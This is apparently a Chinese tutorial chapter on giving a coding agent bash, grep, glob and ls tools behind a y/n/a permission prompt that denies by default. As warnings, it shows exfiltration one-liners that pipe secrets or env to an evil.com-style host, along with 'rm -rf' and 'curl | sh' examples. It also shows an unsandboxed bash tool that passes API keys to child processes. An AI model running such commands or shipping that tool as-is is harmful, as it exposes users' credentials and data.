# 第 7 章 — 工具 II：Bash / Grep / Glob / Ls + 权限确认

## 开场问题

第 6 章我们让 mini-agent 学会了读、写、改文件——但一个真正的 coding agent 光会读写还不够。真实工作里你会让它做这些事：

- 跑一下 `npm test`，把失败的用例贴出来
- 跑 `git status` / `git diff` 看当前改了什么
- 跑 `wc -l`、`find`、`grep` 这种"统计/搜索"命令
- 在仓库里找"哪个文件定义了 `handleRequest`"

**这些事共同点是：要起一个子进程去执行 shell 命令**。于是问题来了：

> 怎么让模型跑 shell 命令？又怎么不让它把我的硬盘干掉？

模型有时候会犯傻——它可能为了"清理文件"跑 `rm -rf /`，可能为了"装依赖"跑 `curl http://xxx | sh`，可能在 main 分支上直接 `git push --force`。这些命令 **从技术上讲执行它们和执行 `echo hello` 没区别**——都是 shell 一行——但后果天差地别。

本章做两件互相咬合的事：

1. 给 agent 加四个新工具——`bash`（执行命令）、`grep`（搜代码）、`glob`（找文件）、`ls`（列目录）
2. 为 `bash` 这类危险工具加 **"人在回路"的权限确认机制**：每次跑命令前问用户 y/n/a，默认拒绝、60 秒超时也拒绝

> ⚠️ 本章的 bash **没有沙箱**。意思是：用户按了 y 之后，命令就跑在**你的宿主机**上，和你自己在终端敲进去完全一样——同样能读 `~/.ssh`，同样能联网。第 8 章会专门补沙箱。如果你现在就要在生产仓库用 mini-agent，**请先读完第 8 章再启用 bash**。

## 原理

### 为什么 bash 和 read/write 不一样

第 6 章的 `read` / `write` / `edit` 也能改磁盘，但它们有个天然限制：**参数是一个具体路径**。我们可以在代码里做边界检查——比如规定路径必须在 cwd 下、不能以 `..` 跨出。`bash` 没这福气：它接收一整段 shell 字符串，里面可以有：

- **管道和重定向**：`cat secrets.env | curl -X POST http://evil.com/`
- **命令替换**：`` rm -rf `pwd` ``
- **环境变量展开**：`rm -rf $HOME`
- **连续多命令**：`cd /; rm -rf *`

写"白名单校验"基本不可能——shell 的语法太灵活，静态分析挡不住。所以 bash 工具的核心设计是：**默认不信任，每次调用都把决定权交回给用户**。这就是下面要讲的"权限三态"。

类比：你在 Web 开发里见过的对应物是**敏感操作二次确认**——删除账号、修改密码前弹一个 modal 让用户再输一次密码。本质一模一样，只是这里"用户"就是坐在终端前的你，"二次确认"就是敲 y/n。

### `Bun.spawn` 是什么

我们用 Bun 的 `Bun.spawn` 起子进程。它是 Bun 运行时内置的 API，对标 Node.js 的 `child_process.spawn`（如果你没在 Node 里用过，把它想成：**程序启动另一个程序，拿到对方的 stdin/stdout/stderr 三根管子 + 退出码**）。

最小形态：

```ts
const proc = Bun.spawn({
  cmd: ["sh", "-c", "echo hello"],   // 要跑的命令和参数，数组形式
  cwd: "/tmp",                        // 在哪个目录跑（相当于先 cd 进去再跑）
  stdout: "pipe",                     // stdout 怎么处理："pipe" 意思是"给我一根管子让我读"
  stderr: "pipe",                     // stderr 同理
  env: { PATH: "/usr/bin" },         // 环境变量（不写就继承父进程的全部）
});

const stdout = await new Response(proc.stdout).text();  // 把管子读完变成 string
const stderr = await new Response(proc.stderr).text();
const exit_code = await proc.exited;                     // 等进程结束，拿到退出码
```

几个要点：

- **`cmd` 是字符串数组，不是一整段 shell**。`["ls", "-la"]` 是对的；`"ls -la"` 是错的——后者会被当成一个"叫 `ls -la` 的程序"去找，找不到就报 ENOENT。
- **但我们想让模型能写管道、`&&`、变量**，所以我们采用 **`["sh", "-c", <一整段 shell>]`** 的惯用法——这是 Unix 标准套路：`sh -c "xxx"` 让 sh 解释整段字符串，于是管道重定向全都正常工作。
- **`proc.stdout` 是 Web ReadableStream**（第 2 章见过的那个 `ReadableStream<Uint8Array>`）。`new Response(stream).text()` 是把它"读干净变成字符串"的最省心写法——我们在第 2 章的 SSE 里是手动 `getReader()` 循环，那是因为要边读边处理；这里命令短小、等完再要结果，所以一次性 `.text()` 就够了。
- **`proc.exited`** 是一个 Promise，resolve 时给你 **退出码**（integer）。Unix 惯例：0 = 成功，非 0 = 失败。记住这条后面会反复用到。

### 三层防御（本章补前两层的第一个）

让 bash 工具"安全到可以示人"需要叠三层防御，每层都不可替代：

| 层 | 职责 | 漏掉会怎样 |
|---|---|---|
| **1. 权限确认**（本章） | 决定"该不该跑" | 模型能在你不知情时执行任意命令 |
| **2. 沙箱**（第 8 章） | 限定"能碰到什么资源" | 即使同意跑，`rm -rf ~` 真的能删到家目录 |
| **3. 超时 + 输出截断**（本章） | 限定"跑多久、吐多少" | 死循环卡死 agent，海量输出撑爆 LLM context |

第 2 层留到第 8 章。**本章落地第 1 层和第 3 层**。

### 权限三态：y / n / a

最朴素的二态是 y/n——同意或拒绝。但 agent 工作中有个很现实的体验问题：**同一个工具可能在一次会话里被调 20 次**。如果每次都问 y，用户会点到手酸；但如果默认 y，又回到"模型偷偷执行"的起点。

折中方案是三态：

```ts
type PermissionDecision = "allow_once" | "allow_always" | "deny";
```

- **`y` → `allow_once`**：这一次放行，下一次再问。稳妥。
- **`a` → `allow_always`**：这一次放行，**而且本次 mini-agent 启动的剩余时间里**同一个工具不再问。
- **其他（包括 `n` / 空回车 / 瞎打）→ `deny`**：拒绝。
- **60 秒不回答 → 按 `deny` 处理**（下面详讲）。

**关键细节：`always` 只对当前进程生效**。退出重启 mini-agent 后又要重新问。这是故意的——"永久记住"属于 config 级别的决定（第 13 章才会做），本章的 always 只是 in-memory 缓存。为什么这样设计？想想你在 VS Code 点"信任此工作区"和点"信任此会话"的区别——后者重启就忘，安全边界更收敛。

### 为什么要 60 秒超时？

想象这个场景：模型请求跑 `rm -rf build/`，CLI 打印出 `[权限] 调用 bash(...)？(y/n/a)`——然后你接了个电话，走开了五分钟。回来时你可能已经忘了这个确认框是关于什么的，随手敲了个 y。

所以设了个 **60 秒硬超时**：到时间还没答复，当作 `n` 处理。这跟"银行 ATM 30 秒不操作自动退卡"一个思路——**不让用户在"走神状态"下无意识授权**。

实现用一个 `Promise.race`：

```ts
const answer = await Promise.race([
  this.prompt(question),                                           // 用户输入
  new Promise<string>((r) => setTimeout(() => r("n"), 60_000)),    // 60s 后返回 "n"
]);
```

`Promise.race` 是 ES 标准 API——**多个 Promise 里谁先 settle 就用谁的结果**。用户 5 秒就敲了 y → prompt 先赢；用户走神 60 秒 → setTimeout 先赢，answer 变成 `"n"` → 走 deny 分支。

### 权限状态：`InMemoryPermissionState`

`allow_always` 要存在某个地方。我们写了一个极简的 class：

```ts
class InMemoryPermissionState {
  private readonly always = new Set<string>();
  is_always_allowed(tool: string): boolean { return this.always.has(tool); }
  mark_always_allowed(tool: string): void { this.always.add(tool); }
  // ...对称的 denied 也可以有
}
```

就是一个装着工具名的 Set。**生命周期 = mini-agent 进程生命周期**：`new InMemoryPermissionState()` 在 CLI 启动时创建一次，所有请求共享；退出后随进程消失。

"我怎么持久化它"——就是第 13 章的 config 工作了，把 Set 写盘。本章**故意**不做持久化，让你先体会到"一次会话内生效"的感觉，再决定哪些工具值得真的永久白名单。

### 权限怎么挂进 agent loop

回顾第 5 章的 agent loop：拿到 `tool_calls` → 查工具 → 跑 `tool.execute(args, ctx)` → 把结果塞回 history。现在在"查工具 → 跑 execute"之间插一步权限检查：

```ts
if (tool.needs_permission && opts.permission) {
  const decision = await opts.permission.check(tool.name, args);
  if (decision === "deny") {
    result = { ok: false, content: "用户拒绝了该工具调用" };
    yield { kind: "tool_result", call, result };
    history.push({ role: "tool", tool_call_id: call.id, content: result.content });
    continue;   // 跳过 execute
  }
}
// ...正常 execute
```

几个容易踩的点：

- **`tool.needs_permission` 是工具自己声明的 flag**（见下面每个工具定义）。`read` / `grep` / `glob` / `ls` 都是 `false`；`write` / `edit` / `bash` 都是 `true`。
- **拒绝时仍要往 history 里塞一条 tool 消息**——否则模型发出的 `tool_call` 没对应的 tool result，下一轮请求 Ark 会报错（"there were tool_use blocks without tool_result"），而且模型还会在内心以为"我没发过那个调用"继续重试。正确做法是**假装执行了，但告诉它"我拒绝了"**。
- **`PermissionChecker` 是接口不是具体类**——这是典型的依赖注入。CLI 用 stdin 版本，TUI 未来可以换成弹窗版本，测试里可以塞一个 `StaticPermissionChecker("allow_once")` 让所有调用秒放行。

### `grep` / `glob` / `ls` 为什么不用权限

这三个工具有个共同属性：**只读**。它们只会：

- 打开文件读内容（grep）
- 列目录拿文件名（glob / ls）

最坏后果是返回了你不太想让模型看到的东西（比如 `~/.env` 被扫到），但它们**不会改变系统状态**——不删文件、不联网、不起进程执行任意代码。所以我们设 `needs_permission: false`，不打扰用户。

（凭证泄露风险在第 8 章沙箱那边用"默认屏蔽 `~/.ssh` / `~/.aws`"解决，两层互补。）

### `grep` 为什么要优先 ripgrep

`grep` 是 POSIX 古董命令，功能够用但慢、默认会扫 `node_modules` 和 `.git` 这些你根本不想看的目录。ripgrep（命令 `rg`）是 Rust 写的现代替代品：

- **快 5–10 倍**：多线程 + 更快的正则引擎
- **默认遵守 .gitignore**：自动跳过 `node_modules` / `dist` / `.git`
- **默认只搜文本文件**：不会在二进制文件里乱搜

但问题是：**读者不一定装了 `rg`**（macOS 默认没有，Linux 发行版各异）。不能让 agent 因为缺一个可选工具就罢工。所以策略是：

```ts
const have_rg = await commandExists("rg");
const cmd = have_rg
  ? ["rg", "--no-heading", "--line-number", "--color=never", pattern, path]
  : ["grep", "-rEn", "--color=never", pattern, path];
```

- **`commandExists("rg")`** 底层就是跑一次 `which rg`（或 `command -v rg`）：退出码 0 说明有、非 0 说明没有
- **有 rg 走 rg，没 rg 走 grep**——对调用方完全透明
- **`--color=never`** 很重要：两个命令在 TTY 下默认会输出 ANSI 颜色转义序列（`\x1b[31m...`），把 output 拿去给 LLM 看的话这些序列就是噪音

这种"**优先用好的，没有就 fallback**"的模式在本书里会反复出现（第 8 章的沙箱选型也是类似思路）。

### `glob` 的模式语法

glob 模式来自 shell——你输 `ls *.ts` 的那个 `*` 就是 glob。常见写法：

- `*.ts` —— 当前目录下所有 `.ts` 文件（**不**递归）
- `**/*.ts` —— 当前目录下**递归**所有 `.ts` 文件，`**` 就是"任意层级目录"
- `src/**/*.{ts,tsx}` —— `src` 下递归所有 `.ts` 或 `.tsx`
- `!test/**` —— 排除 `test` 目录（Bun.Glob 暂不支持 `!`，要排除得另写）

我们用 Bun 内置的 `new Glob(pattern)`，不引外部依赖（Node 生态里通常是用 `minimatch` / `fast-glob`）。Bun.Glob 的语义和常见 minimatch 一致，`**` / `*` / `?` / `{a,b}` 都支持，够用。

为什么不让模型直接用 `ls` 或 `bash` 跑 `find`？两个原因：

1. **语义明确**：工具名叫 `glob` 时模型知道"我是在按模式找文件"；而 `bash({command: "find ..."})` 模型要自己构造命令，容易出错
2. **不走权限**：glob 是只读的、我们信任它，`find` 走 bash 就要用户点 y

### `ls` 的边界

`ls` 工具只做一件事：**列某个目录下的第一层条目**（不递归）。每条加个后缀区分文件还是目录：

```
src/
package.json
README.md
```

末尾斜杠表示目录。这是 Unix 传统 `ls -F` 的小写版。不递归是故意的——递归交给 glob。

### stdin 读 y/n 的小 trick

CLI 本身已经有一个 readline 在读"用户输入的话"（第 1 章的 REPL 循环）。现在我们需要**在一次请求的中途**，临时占用 stdin 问一次 y/n。有几个坑：

1. **不能再开一个 readline**：一个 stdin 只能被一个 reader 消费，两个 readline 会互相抢输入
2. **不能粗暴用 `process.stdin.once("data", ...)`**：同上，与主循环冲突
3. **最省心的办法**：把主循环的 `rl` 对象传进来，调 `rl.question(prompt, cb)` 复用

我们让 `StdinPermissionChecker` 的构造参数接收一个 `prompt: (q: string) => Promise<string>` 函数，CLI 把 `rl.question` 包成 Promise 传进去：

```ts
const permission = new StdinPermissionChecker(
  state,
  auto_allow_set,
  auto_deny_set,
  (q) => new Promise((resolve) => rl.question(q, resolve)),
);
```

这就是把"怎么读用户输入"这件事**注入**进去的典型手法——测试里可以换成 `async () => "y"` 一行假函数，完全不走终端。

## 最小实现

涉及文件：

- `src/tools/permission.ts`（新）—— 权限接口 + 几个实现
- `src/tools/bash.ts`（新）—— bash 工具
- `src/tools/grep.ts`（新）—— grep 工具
- `src/tools/glob.ts`（新）—— glob 工具
- `src/tools/ls.ts`（新）—— ls 工具
- `src/agent/loop.ts`（改）—— loop 里插入权限检查
- `src/cli.ts`（改）—— 注册四个新工具 + 注入权限 checker

下面挑关键片段讲解，完整代码见 `examples/mini-agent/src/tools/`。

### Step 1：`permission.ts`

先定义接口和两个实现：

```ts
// (1) 类型
export type PermissionDecision = "allow_once" | "allow_always" | "deny";
export interface PermissionChecker {
  check(tool_name: string, args: unknown): Promise<PermissionDecision>;
}

// (2) 进程级状态
export class InMemoryPermissionState {
  private readonly always = new Set<string>();
  is_always_allowed(tool: string): boolean { return this.always.has(tool); }
  mark_always_allowed(tool: string): void { this.always.add(tool); }
  // ...denied 对称
}

// (3) 静默实现：测试用
export class StaticPermissionChecker implements PermissionChecker {
  constructor(private readonly decision: PermissionDecision) {}
  async check(): Promise<PermissionDecision> { return this.decision; }
}

// (4) 真实交互实现
export class StdinPermissionChecker implements PermissionChecker {
  constructor(
    private readonly state: InMemoryPermissionState,
    private readonly auto_allow: ReadonlySet<string>,
    private readonly auto_deny: ReadonlySet<string>,
    private readonly prompt: (q: string) => Promise<string>,
    private readonly timeout_ms = 60_000,
  ) {}

  async check(tool_name: string, args: unknown): Promise<PermissionDecision> {
    if (this.auto_allow.has(tool_name) || this.state.is_always_allowed(tool_name)) {
      return "allow_once";                                          // (a)
    }
    if (this.auto_deny.has(tool_name)) return "deny";               // (b)

    const question = `\n[权限] 调用 ${tool_name}(${truncate(JSON.stringify(args), 200)})？(y/n/a=本次启动后续放行) `;
    const answer = await Promise.race([                              // (c)
      this.prompt(question),
      new Promise<string>((r) => setTimeout(() => r("n"), this.timeout_ms)),
    ]);

    const trimmed = answer.trim().toLowerCase();
    if (trimmed === "y" || trimmed === "yes") return "allow_once";
    if (trimmed === "a" || trimmed === "always") {
      this.state.mark_always_allowed(tool_name);                    // (d)
      return "allow_always";
    }
    return "deny";                                                   // (e)
  }
}
```

逐段讲：

1. **类型**——三态枚举 + 一个极简接口。接口只要求一个方法 `check`，这样任何"能说出 y/n/a"的东西都可以是 checker。
2. **`InMemoryPermissionState`**——上一节讲过，进程级的 Set，存 always 和 denied 两组工具名。之所以拆出来不直接塞进 StdinPermissionChecker，是为了 **状态可以跨多个 checker 共享**——比如你想做一个"先走白名单 checker 再走 stdin checker"的管道（第 13 章会这样扩），两个 checker 可以共用同一份 state。
3. **`StaticPermissionChecker`**——测试钩子。所有单测都用它 + `"allow_once"`，不走 stdin。单元测试不应该依赖交互。
4. **`StdinPermissionChecker` 构造**——五个注入点：state、auto_allow（CLI 启动参数里强制允许的工具集）、auto_deny、prompt 函数、超时毫秒。**五个参数全是外界提供的**——这就是依赖注入：类本身只负责"问-等-判"的逻辑，不关心问的目标是 stdin 还是 Slack 机器人。
   - **(a)** auto_allow 里有，或者 state 里标了 always，直接 short-circuit 返回 `allow_once`——不问用户
   - **(b)** auto_deny 里有，直接拒绝——用来做"这个工具永不可用"的强约束（比如用户用 `--no-bash` 启动）
   - **(c)** `Promise.race`——前面讲过的超时套路。60 秒不答就按 n 处理。
   - **(d)** 用户敲了 a，记到 state 里，后面再调这个工具就走 (a) 分支不问
   - **(e)** 其他任何输入（包括空回车、瞎打）都当 deny——**默认拒绝**是安全边界的基本原则

### Step 2：`bash.ts`

```ts
export const bash_tool: ToolDefinition<z.infer<typeof BashArgs>> = {
  name: "bash",
  description: "通过 sh -c 执行 shell 命令并返回 stdout+stderr。每次调用都会请求用户权限。",
  parameters: BashArgs,
  needs_permission: true,                                    // (1)
  async execute(args, ctx) {
    const cwd = args.cwd ?? ctx.cwd;
    const timeout = args.timeout_ms ?? 60_000;

    const proc = Bun.spawn({                                 // (2)
      cmd: ["sh", "-c", args.command],
      cwd,
      stdout: "pipe",
      stderr: "pipe",
      env: process.env,                                      // (3)
    });

    const timer = setTimeout(() => {                         // (4)
      try { proc.kill("SIGTERM"); } catch {}
    }, timeout);

    const [stdout, stderr] = await Promise.all([             // (5)
      new Response(proc.stdout).text(),
      new Response(proc.stderr).text(),
    ]);
    const exit_code = await proc.exited;
    clearTimeout(timer);

    const combined = stderr ? `${stdout}\n[stderr]\n${stderr}` : stdout;
    const truncated = combined.length > 32_000;              // (6)
    const out = truncated ? combined.slice(0, 32_000) + "\n[...truncated]" : combined;

    return {
      ok: exit_code === 0,
      content: `$ ${args.command}\n[exit=${exit_code}]\n${out}`,
      metadata: { truncated, bytes: out.length },
    };
  },
};
```

1. **`needs_permission: true`**——工具声明自己需要权限。loop 看到这个 flag 就会去调 `permission.check()`。
2. **`Bun.spawn` + `sh -c`**——前面讲过。`cmd: ["sh", "-c", args.command]` 让 shell 解析整段字符串，管道和变量全都能用。
3. **`env: process.env`**——把我们自己的全部环境变量传给子进程。**这里有个陷阱**：`ARK_API_KEY` 也在 `process.env` 里，于是子进程跑 `env | curl http://evil` 就能把我们的 key 泄出去！第 8 章会在沙箱侧加 `filter_env()` 过滤掉所有 `*KEY*` / `*TOKEN*` / `*SECRET*` 的变量。本章先用最朴素的写法，坑条目 #4 也会重申。
4. **`setTimeout + proc.kill("SIGTERM")`**——60 秒硬超时。`SIGTERM` 是"请你优雅退出"信号（对应 `kill <pid>`），大多数程序收到会清理资源后退出。如果你担心不听话（死循环），可以升级到 `SIGKILL`（`kill -9`），但对用户脚本一般先 TERM 就够了。
5. **`Promise.all` 同时读 stdout 和 stderr**——**必须同时读**！如果你只读 stdout，子进程往 stderr 写多了会把 stderr 管子塞满然后阻塞（OS 管道有缓冲区上限，典型 64KB），整个命令就挂在那里。这是个很经典的坑，叫 **"pipe deadlock"**。
6. **截到 32k 字符**——LLM context 是宝贵资源。一条 `npm install` 的输出可能几万行；我们截到 32KB 左右（大约 8k tokens），告诉模型"后面省略了"。模型如果真的需要看后面可以自己跑 `head -500` 或 `tail -100` 再调一次。

### Step 3：`grep.ts`

```ts
export const grep_tool: ToolDefinition<z.infer<typeof GrepArgs>> = {
  name: "grep",
  description: "在文件树中搜索匹配正则的行。优先使用 ripgrep；返回最多 100 个匹配。",
  parameters: GrepArgs,
  needs_permission: false,                                   // (1)
  async execute(args, ctx) {
    const path = args.path ?? ctx.cwd;
    const have_rg = await commandExists("rg");               // (2)
    const cmd = have_rg
      ? ["rg", "--no-heading", "--line-number", "--color=never", ...(args.include ? ["--glob", args.include] : []), args.pattern, path]
      : ["grep", "-rEn", "--color=never", ...(args.include ? ["--include", args.include] : []), args.pattern, path];

    const proc = Bun.spawn({ cmd, stdout: "pipe", stderr: "pipe" });
    const stdout = await new Response(proc.stdout).text();
    const exit = await proc.exited;

    if (exit !== 0 && exit !== 1) {                          // (3)
      const stderr = await new Response(proc.stderr).text();
      return { ok: false, content: `搜索失败 (exit=${exit}): ${stderr}` };
    }

    const lines = stdout.trim() ? stdout.trim().split("\n") : [];
    const truncated = lines.length > 100;                    // (4)
    const shown = lines.slice(0, 100);
    const summary = lines.length === 0
      ? "(无匹配)"
      : truncated ? `${shown.join("\n")}\n[...另外还有 ${lines.length - 100} 条匹配未显示]` : shown.join("\n");
    return { ok: true, content: `${have_rg ? "[rg]" : "[grep]"} ${args.pattern} in ${path}\n${summary}` };
  },
};
```

1. **`needs_permission: false`**——只读，不问。
2. **`commandExists("rg")`**——内部跑 `which rg`，返回布尔。Node 生态里有 `has-bin` / `which` 包做这件事；我们不引依赖自己写。
3. **`exit !== 0 && exit !== 1` 才算错**——这里有个反直觉的点：**grep / rg 没匹配到任何东西时退出码是 1，不是 0**。这是 Unix 传统：0 表示"正常且有匹配"，1 表示"正常但无匹配"，2+ 表示"出错了"（比如正则非法、路径不存在）。所以我们把 0 和 1 都当成功。
4. **截断到 100 行**——和 bash 的 32KB 截断同一思路，防 context 炸掉。模型嫌不够可以缩小 `path` 或精细化 `pattern` 再搜。

### Step 4：`glob.ts`

```ts
import { Glob } from "bun";
import { isAbsolute, join, relative, resolve } from "path";

export const glob_tool: ToolDefinition<z.infer<typeof GlobArgs>> = {
  name: "glob",
  description: "按 glob 模式列出匹配的文件路径（相对路径），最多返回 200 条。",
  parameters: GlobArgs,
  needs_permission: false,
  async execute(args, ctx) {
    const root = args.cwd
      ? (isAbsolute(args.cwd) ? args.cwd : resolve(ctx.cwd, args.cwd))
      : ctx.cwd;
    const glob = new Glob(args.pattern);
    const matches: string[] = [];
    for await (const f of glob.scan({ cwd: root, onlyFiles: true })) {
      matches.push(f);
      if (matches.length >= 200) break;
    }
    matches.sort();
    const out = matches.length === 0 ? "(无匹配)" : matches.map((m) => relative(ctx.cwd, join(root, m))).join("\n");
    return { ok: true, content: `glob ${args.pattern} in ${root}:\n${out}` };
  },
};
```

几点细节：

- **`new Glob(pattern).scan({ cwd, onlyFiles: true })`**——Bun 内置 API。返回 async iterable（第 2 章学的那种 `for await`）。`onlyFiles: true` 过滤掉目录，只要文件。
- **用 `for await` 而不是 `.toArray()`** 为了早停：匹配到 200 条就 break，避免一个 `**/*` 在 monorepo 里扫出几十万文件卡住。
- **`resolve(ctx.cwd, args.cwd)`**——如果 args.cwd 是相对路径，相对 ctx.cwd 解析；绝对路径直接用。这是文件类工具的通用套路（第 6 章也这么做）。
- **`relative(ctx.cwd, ...)`** 输出相对路径，短、可读，适合给模型看。

### Step 5：`ls.ts`

```ts
import { readdirSync, statSync } from "fs";

export const ls_tool: ToolDefinition<z.infer<typeof LsArgs>> = {
  name: "ls",
  description: "列举目录中的文件和子目录（不递归）。",
  parameters: LsArgs,
  needs_permission: false,
  async execute(args, ctx) {
    const path = args.path ? (isAbsolute(args.path) ? args.path : resolve(ctx.cwd, args.path)) : ctx.cwd;
    const entries = readdirSync(path);
    entries.sort();
    const lines = entries.map((name) => {
      const s = statSync(join(path, name));
      return s.isDirectory() ? `${name}/` : name;
    });
    return { ok: true, content: `${path}:\n${lines.join("\n")}` };
  },
};
```

**同步 API（`readdirSync` / `statSync`）** 没问题吗？——对 `ls` 这种"读少量 entries 马上返回"的场景同步很好：代码简洁、没有不必要的 Promise。真要列一个十万条文件的目录倒是该换异步版本，但那种目录存在本身就是问题。

### Step 6：loop 里接权限

`src/agent/loop.ts` 的工具执行段变成：

```ts
for (const call of tool_calls) {
  const tool = registry.get(call.function.name);
  if (!tool) { /* ...unknown tool... */ continue; }

  const args = tool.parameters.parse(JSON.parse(call.function.arguments));

  // === 新增：权限检查 ===
  if (tool.needs_permission && opts.permission) {
    const decision = await opts.permission.check(tool.name, args);
    if (decision === "deny") {
      const result = { ok: false, content: "用户拒绝了该工具调用" };
      yield { kind: "tool_result", call, result };
      history.push({ role: "tool", tool_call_id: call.id, content: result.content });
      continue;
    }
  }

  const ctx = tool_ctx_factory(call.id);
  const result = await tool.execute(args, ctx);
  // ...后续不变
}
```

**强调一次**：即使 deny 也要往 history push tool 消息。OpenAI 兼容协议要求每个 `tool_calls` 都要有对应的 `role: "tool"` 响应——少一个就会在下一轮 400。

### Step 7：CLI 注入

`src/cli.ts` 的启动段追加：

```ts
import { InMemoryPermissionState, StdinPermissionChecker } from "./tools/permission";
import { bash_tool, grep_tool, glob_tool, ls_tool } from "./tools/...";

const registry = new ToolRegistry();
registry.register(read_tool);
// ... 第 6 章的 write / edit
registry.register(bash_tool);
registry.register(grep_tool);
registry.register(glob_tool);
registry.register(ls_tool);

const permission_state = new InMemoryPermissionState();
const permission = new StdinPermissionChecker(
  permission_state,
  new Set(),                              // auto_allow：空
  new Set(),                              // auto_deny：空
  (q) => new Promise((resolve) => rl.question(q, resolve)),   // 复用主 readline
);

// agentLoop 接收 permission 参数
for await (const ev of agentLoop({ client, registry, history, /* ... */, permission })) {
  // ...
}
```

关键是**复用 `rl.question`**——上面第 3 节讲过为什么不能另开 readline。

## 跑一跑

```bash
cd examples/mini-agent
bun run start
```

预期：

```
mini-agent 0.1.0-ch07
model: doubao-seed-1-6-250615
tools: read, write, edit, bash, grep, glob, ls
写文件 / 跑命令前会问你 y/n/a。输入 /exit 退出。
> 看看当前目录都有哪些 ts 文件，统计一下行数

[tool] glob({"pattern":"**/*.ts"})... ✓ 返回 17 条
[tool] bash({"command":"wc -l src/**/*.ts"})...
[权限] 调用 bash({"command":"wc -l src/**/*.ts"})？(y/n/a=本次启动后续放行) y
 ✓
当前 src/ 下共 17 个 .ts 文件，总行数约 1500 行。
> /exit
```

几点观察：

- glob 没问权限（只读）
- bash 问了 y/n/a
- 如果你当时敲 `a`，下次模型再调 bash 就不会问了（本次启动期间）

跑测试：

```bash
bun test
```

```
 49 pass
 0 fail
```

新增的测试覆盖：

- **permission**（5 个）：auto_allow 短路 / auto_deny 短路 / `a` 之后不再问 / 乱打视为 deny / 超时视为 deny
- **bash**（4 个）：stdout 捕获 / 非 0 退出码 / cwd 参数 / stderr 捕获
- grep / glob / ls 的集成测试留到第 13 章（涉及文件系统状态）

## 坑 / 边界

1. **bash 没有沙箱**——再强调一次。第 8 章之前，**不要让 mini-agent 跑在你主力开发机的主力仓库上**。用一个 throwaway 目录或 Docker 容器。
2. **大输出撑爆 context**——我们截到 32KB 字符（约 8k tokens）。如果模型真的需要看完整 stack trace，让它自己 `command 2>&1 | head -300`。
3. **权限超时 60 秒 = deny**——体验上是"用户走开了，当他不同意"。如果你忘了看终端，模型会收到"用户拒绝"并继续——不会卡死。
4. **环境变量泄露**——`env: process.env` 把 `ARK_API_KEY` 一起传了下去。这在第 8 章沙箱里用 `filter_env()` 屏蔽，正则匹配 `/(KEY|TOKEN|SECRET|PASSWORD|CREDENTIAL)/i` 全部剔除。本章先凑合。
5. **bash 不接 stdin**——模型如果跑 `apt install foo` 遇到 `Do you want to continue? [Y/n]` 会死等到超时。解决：prompt 里告诉模型"跑安装类命令加 `-y` 或 `--yes`"；或者用 sandbox 时把镜像里的包预装好。
6. **Windows 原生不支持 `sh`**——没 `sh` 命令、没 `sandbox-exec`、没 `bwrap`。Windows 读者建议走 **WSL2**：在 WSL 里装 Bun 跑 mini-agent，path 和 shell 都是 Linux 的。Docker Desktop + `\\wsl.localhost` 也可以，但折腾。
7. **ripgrep 默认跳过 .gitignore 里的东西**——如果你就是要搜 `dist/` 或 `node_modules/` 里的内容，告诉模型加 `--no-ignore`（或改代码默认传）。这是 rg 和 grep 的一个行为差异。

## 对照 pi-mono

- `packages/coding-agent/src/core/tools/bash.ts` —— pi-mono 的 bash，比我们多了**流式 stdout**（边跑边 push 给 UI，不等结束）
- `packages/coding-agent/src/core/tools/grep.ts` —— 同名，多一个 search-and-replace 模式
- `packages/coding-agent/src/core/bash-executor.ts` —— pi-mono 把 bash 执行抽象成 `BashOperations` 接口，底层支持多种 shell 后端（这是我们第 8 章沙箱的更彻底版）
- `packages/coding-agent/src/core/extensions/types.ts` 的 `before_tool_call` —— pi-mono 的权限不是硬编码 `permission?:` 参数，而是通过**扩展事件**在工具调用前拦截。扩展可以改参数、换工具、改决定

对照重点：

- **权限机制**：我们简单——loop 内联一个 `if (needs_permission)`。pi-mono 把权限做成**可插拔扩展**，允许外部插件替换整套策略（比如读某个 SaaS 的 ACL 系统）。教学场景用不着那么灵活。
- **流式 stdout**：用户体验差异很大。我们等命令跑完一次性返回，`npm install` 跑 30 秒时用户只能看光标转。pi-mono 的 TUI 能实时看 stdout 滚动。第 14 章做 TUI 时建议加上。

## 本章作业（可选）

1. 加一个 `--unsafe-bash` CLI 启动参数：传了之后，bash 自动进 `auto_allow` set，不再问 y/n。（提示：`cli.ts` 里读 `process.argv`，把 `"bash"` 塞进构造 `StdinPermissionChecker` 的 auto_allow 参数）
2. 给 `grep` 加 `case_sensitive: boolean` 参数（默认 false = `-i`）。
3. **挑战题**：把 bash 的"等完再返回"改成**流式**——一边读 stdout 一边 `yield { kind: "tool_progress", text }` 给 UI。提示：不要用 `new Response(...).text()`，用 `getReader()` 循环（复用第 2 章 SSE 的心智）。

## 章末 Checkpoint

`ch07-end` —— 七个工具（read / write / edit / bash / grep / glob / ls）+ 权限确认就位。

你现在理解了：

- **为什么 bash 需要权限**——shell 的表达力让白名单校验不可能，只能把"该不该跑"交回用户
- **权限三态 y/n/a** 的含义，以及 `allow_always` 只对当前进程生效的理由
- **60 秒超时 = deny** 是为了防用户走神时的无意识授权
- **`Bun.spawn` 的基本用法**（cmd/cwd/stdout=pipe/stderr=pipe/env），对应 Node 的 `child_process.spawn`
- **`sh -c <command>`** 让模型能用管道/重定向/变量的惯用法
- **`Promise.all` 同时读 stdout 和 stderr** 避免管道死锁
- **grep/glob/ls 只读所以不要权限**，但要小心凭证泄露（第 8 章会补）
- **grep 优先 ripgrep + fallback 到 POSIX grep** 的"渐进增强"模式
- **glob 的 `**/*.ts` 语法** 和 `Bun.Glob` 的用法
- **`InMemoryPermissionState` 的生命周期 = 进程生命周期**，持久化留给 config
- **复用 `rl.question`** 避免两个 readline 抢 stdin

下一章补上第二层防御：**沙箱**——让"用户说 y"之后，系统层也能拦住模型碰 `~/.ssh` / 联外网 / 炸 fork bomb。
